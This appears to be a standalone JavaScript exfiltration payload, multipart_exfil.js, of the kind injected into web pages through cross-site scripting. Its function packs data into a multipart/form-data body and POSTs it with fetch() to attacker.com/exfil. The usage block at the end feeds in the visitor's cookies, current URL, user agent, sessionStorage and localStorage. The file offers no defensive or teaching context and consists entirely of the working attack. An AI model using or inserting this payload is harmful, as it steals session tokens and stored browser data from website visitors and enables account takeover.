// multipart_exfil.js - Send data as multipart/form-data
function exfilMultipart(data) {
    const boundary = '----WebKitFormBoundary' + Math.random().toString(36).substr(2, 16);
    const body = [];
    
    // Add each field
    Object.keys(data).forEach(key => {
        body.push('--' + boundary);
        body.push(`Content-Disposition: form-data; name="${key}"`);
        body.push('');
        body.push(typeof data[key] === 'object' ? JSON.stringify(data[key]) : data[key]);
    });
    
    body.push('--' + boundary + '--');
    
    fetch('https://attacker.com/exfil', {
        method: 'POST',
        headers: {
            'Content-Type': `multipart/form-data; boundary=${boundary}`,
        },
        body: body.join('\r\n')
    });
}

// Usage
exfilMultipart({
    cookie: document.cookie,
    url: window.location.href,
    userAgent: navigator.userAgent,
    sessionStorage: JSON.stringify(sessionStorage),
    localStorage: JSON.stringify(localStorage)
});
